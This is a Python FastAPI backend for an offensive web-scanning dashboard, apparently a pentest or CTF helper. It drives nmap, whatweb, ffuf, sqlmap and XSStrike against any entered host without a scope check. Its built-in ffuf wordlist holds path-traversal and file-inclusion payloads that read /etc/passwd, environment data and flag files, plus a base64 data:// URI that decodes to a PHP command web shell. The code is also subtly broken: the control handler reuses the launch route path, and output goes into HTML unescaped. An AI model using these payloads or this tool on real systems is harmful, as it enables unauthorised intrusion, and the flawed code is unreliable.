import os
import signal
import tempfile
from fastapi import FastAPI, Form, Request
from fastapi.responses import HTMLResponse
from fastapi.templating import Jinja2Templates

from helpers.validators import is_tool_installed, extract_pure_host
from logics.orchestrator import run_nslookup, run_nmap_robust, run_nmap_os_detection, run_curl_headers, run_ping_probe, run_whatweb_stack, run_ffuf_fuzzer
from logics.orchestrator import (
    run_sqlmap_orchestration, 
    run_xsstrike_orchestration, 
    ACTIVE_VULN_PROCESS
)

app = FastAPI()
templates = Jinja2Templates(directory="templates")

# Simple dictionary tracking current targeted domain space configuration memory
CURRENT_SESSION = {"target_host": None, "resolved_ip": None}

@app.get("/", response_class=HTMLResponse)
async def read_dashboard(request: Request):
    return templates.TemplateResponse(request=request, name="index.html")

# Endpoint 1: Simply sets the target and reveals the unlocked action panels
@app.post("/target/set", response_class=HTMLResponse)
async def set_active_target(request: Request, target: str = Form(...)):
    clean = extract_pure_host(target)
    if not clean:
        return '<div style="color: #ef4444;">[!] Error: Invalid URL/Hostname format pattern.</div>'
    
    CURRENT_SESSION["target_host"] = clean
    CURRENT_SESSION["resolved_ip"] = None  # Clear past cached IP pointers
    
    # Render and return the partial grid card dashboard blocks directly
    return templates.TemplateResponse(request=request, name="partials/grid.html")

# Endpoint 2: Box 1 triggers this route natively
@app.post("/scan/nslookup", response_class=HTMLResponse)
async def box_dns_endpoint():
    host = CURRENT_SESSION.get("target_host")
    if not host:
        return "[!] Target state uninitialized."
    
    if not is_tool_installed("nslookup"):
        return "[!] Dependency Error: 'nslookup' binary absent from path env."
        
    result = await run_nslookup(host)
    
    if result["status"] == "success":
        CURRENT_SESSION["resolved_ip"] = result["ip"] # Cache the IP for nmap to pull instantly
        return f"[+] RESOLVED HOSTRATION MAPPING:\nHost: {host}\nIP Found: {result['ip']}\n\n--- Raw Details ---\n{result['raw']}"
    else:
        return f"[-] Resolution Blocked:\n{result['message']}"


# Endpoint 3: Box 2 triggers this route natively
@app.post("/scan/nmap", response_class=HTMLResponse)
async def box_nmap_endpoint(scan_mode: str = Form("basic")):
    # Defensive logic: look for resolved IP first, fallback to target hostname string
    target_ip = CURRENT_SESSION.get("resolved_ip")
    fallback_host = CURRENT_SESSION.get("target_host")
    
    scan_target = target_ip if target_ip else fallback_host
    
    if not scan_target:
        return "[!] Target state uninitialized."
        
    if not is_tool_installed("nmap"):
        return "[!] Dependency Error: 'nmap' binary absent from path env."
        
    # Pass the user's explicit choice into our refactored background orchestrator function
    result = await run_nmap_robust(scan_target, scan_mode)
    
    if result["status"] == "success":
        return f"<pre>{result['raw']}</pre>"
    else:
        return f"[-] Scanner operational fault:\n{result['message']}"
    

@app.post("/scan/fingerprint", response_class=HTMLResponse)
async def box_fingerprint_endpoint(tool: str = Form(...)):
    host = CURRENT_SESSION.get("target_host")
    ip = CURRENT_SESSION.get("resolved_ip")
    
    # Choose best fit resource pointer depending on individual utility tolerances
    active_target = ip if (ip and tool in ["ping", "os_detect"]) else host
    
    if not active_target:
        return "[!] Target scope uninitialized. Run DNS mapping or initialize target first."

    # Router logic matching dropdown options to orchestrator functions
    if tool == "ping":
        if not is_tool_installed("ping"): return "[!] System Error: 'ping' binary missing."
        result = await run_ping_probe(active_target)
        
    elif tool == "curl":
        if not is_tool_installed("curl"): return "[!] System Error: 'curl' binary missing."
        result = await run_curl_headers(active_target)
        
    elif tool == "whatweb":
        if not is_tool_installed("whatweb"): return "[!] System Error: 'whatweb' binary missing."
        result = await run_whatweb_stack(active_target)
        
    elif tool == "os_detect":
        if not is_tool_installed("nmap"): return "[!] System Error: 'nmap' binary missing for OS detection."
        result = await run_nmap_os_detection(active_target)
        
    else:
        return "[!] Invalid tool operational assignment parameter."

    # Return standard formatting back to #fp-output block
    if result["status"] == "success":
        return result["raw"]
    return f"[-] Module Execution Failure:\n{result['message']}"


@app.post("/scan/ffuf", response_class=HTMLResponse)
async def box_ffuf_endpoint(fuzz_url: str = Form(...), fuzz_wordlist: str = Form(None)):
    if not is_tool_installed("ffuf"):
        return "[!] Dependency Error: 'ffuf' binary missing from system PATH variables."
        
    if "FUZZ" not in fuzz_url:
        return "[!] Configuration Error: Target URL string must explicitly contain the target 'FUZZ' keyword directive parameter."

    # Decide whether to safely deploy our custom list or trace an existing local wordlist file path
    wordlist_to_use = None
    is_temp_file = False
    
    if fuzz_wordlist and fuzz_wordlist.strip():
        clean_path = fuzz_wordlist.strip()
        if not os.path.exists(clean_path):
            return f"[-] File Error: Provided path custom wordlist was not found: {clean_path}"
        wordlist_to_use = clean_path
    else:
        # User left field blank -> dynamically spin up a temporary text file populated with our custom payload list
        try:
            built_in_payloads = [
                "../etc/passwd",
                "../../etc/passwd",
                "../../../../../../etc/passwd",
                "../../proc/self/environ",
                "../../app/flag.txt",
                "../../flag",
                "../../home/user/flag.txt",
                "../../var/log/apache2/access.log",
                "../../../../var/log/nginx/access.log",
                "../../../../../../proc/self/environ",
                "../../etc/passwd%00",
                "../../etc/passwd%00.jpg",
                "../../etc/passwd.jpg",
                "../../etc/passwd.php",
                "..%c0%ae/..%c0%ae/etc/passwd",
                "..\\/..\\/etc\\/passwd",
                "..\\\\..\\\\etc\\\\passwd",
                "php://filter/convert.base64-encode/resource=index.php",
                "php://input",
                "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+"
            ] + ["../" * i + "etc/passwd" for i in range(6, 15)]
            
            # Create a secure temp file context that persists long enough for our subprocess thread to grab it
            temp_file = tempfile.NamedTemporaryFile(mode='w+', delete=False, suffix='.txt')
            for payload in built_in_payloads:
                temp_file.write(f"{payload}\n")
            temp_file.close()
            
            wordlist_to_use = temp_file.name
            is_temp_file = True
        except Exception as e:
            return f"[-] File System Exception encountered while constructing internal payload list matrix: {str(e)}"

    # Run the fuzzing orchestration task execution profile block
    from logics.orchestrator import run_ffuf_fuzzer
    result = await run_ffuf_fuzzer(fuzz_url, wordlist_to_use)
    
    # Garbage collection block: Clean up the file path immediately if it was a temporary run list
    if is_temp_file and os.path.exists(wordlist_to_use):
        os.remove(wordlist_to_use)
        
    if result["status"] == "success":
        return result["raw"]
    return f"[-] Fuzzer Error Resolution Fault:\n{result['message']}"


@app.post("/scan/vuln/launch", response_class=HTMLResponse)
async def vuln_launch_endpoint(vuln_tool: str = Form(...), vuln_url: str = Form(...), vuln_param: str = Form(None)):
    
    if "sqlmap" in vuln_tool:
        if not is_tool_installed("sqlmap"):
            return '<div class="output-area" style="color:#ef4444;">[!] sqlmap is not globally installed.</div>'
            
        # Fire off our tracking manager pipeline loop
        result = await run_sqlmap_orchestration(vuln_url, vuln_tool, vuln_param)
        
        if result["status"] == "paused":
            # Throw intercept message down onto dashboard alongside dedicated option control buttons
            return f"""
            <div style="background: #2a1b11; border-left: 4px solid #ff9f43; padding: 12px; margin-bottom: 10px; border-radius: 4px;">
                <strong style="color: #ff9f43;">⚠️ Pipeline Intercept Alert:</strong><br>
                <small style="color:#aaa;">Sqlmap issued the following warning message profile:</small>
                <pre style="color:#ff9f43; background:#1a0f0a; padding:8px; font-size:12px;">{result['message']}</pre>
                <p style="font-size: 13px;">Would you like to force the engine to override this warning and proceed testing deep heuristic structures?</p>
                
                <div style="display:flex; gap:10px; margin-top:10px;">
                    <button class="tool-btn" hx-post="/scan/vuln/control?action=continue" hx-target="#vuln-interactive-zone" style="color:#00ff66; border-color:#00ff66;">Continue Scan</button>
                    <button class="tool-btn" hx-post="/scan/vuln/control?action=kill" hx-target="#vuln-interactive-zone" style="color:#ef4444; border-color:#ef4444;">Terminate Run</button>
                </div>
            </div>
            <div class="output-area" style="opacity:0.5; max-height:150px; overflow-y:auto;">
                <strong>Logs gathered prior to halt condition event:</strong>\n{result['accumulated_log']}
            </div>
            """
            
        elif result["status"] == "success":
            return f'<pre class="output-area">{result["raw"]}</pre>'
        else:
            return f'<div class="output-area" style="color:#ef4444;">[-] Error: {result["message"]}</div>'
            
    elif vuln_tool == "xsstrike":
        result = await run_xsstrike_orchestration(vuln_url, vuln_param)
        return f'<pre class="output-area">{result["raw"]}</pre>'

# Controller route to manage the user's interactive button decisions
@app.post("/scan/vuln/launch", response_class=HTMLResponse)
async def vuln_control_endpoint(action: str):
    proc = ACTIVE_VULN_PROCESS["proc_handle"]
    
    if not proc or ACTIVE_VULN_PROCESS["status"] != "paused":
        return '<div class="output-area" style="color:#ef4444;">[!] Active system operation handles have expired or went offline.</div>'
        
    if action == "continue":
        try:
            # 🚀 RESUME: Send SIGCONT signal down to the shell OS layer to let the execution thread continue
            os.kill(proc.pid, signal.SIGCONT)
            ACTIVE_VULN_PROCESS["status"] = "running"
            
            # Read out the remainder text content inside stdout pipe
            while True:
                line_bytes = await proc.stdout.readline()
                if not line_bytes:
                    break
                ACTIVE_VULN_PROCESS["stdout_accumulator"] += line_bytes.decode(errors='ignore')
                
            await proc.wait()
            ACTIVE_VULN_PROCESS["status"] = "completed"
            return f"""
            <div style="color:#00ff66; margin-bottom:8px;">[+] Overridden scan execution loop successfully concluded.</div>
            <pre class="output-area">{ACTIVE_VULN_PROCESS['stdout_accumulator']}</pre>
            """
        except Exception as e:
            return f'<div class="output-area" style="color:#ef4444;">[-] Execution resumption error: {str(e)}</div>'
            
    elif action == "kill":
        try:
            proc.terminate() # Safely close process handle tracking trees
            ACTIVE_VULN_PROCESS["status"] = "terminated"
            return '<div class="output-area" style="color:#ef4444;">[*] Background assessment process terminated successfully. Terminal memory stack flushed.</div>'
        except Exception as e:
            return f'<div class="output-area" style="color:#ef4444;">[-] Error trying to terminate pipeline process handles: {str(e)}</div>'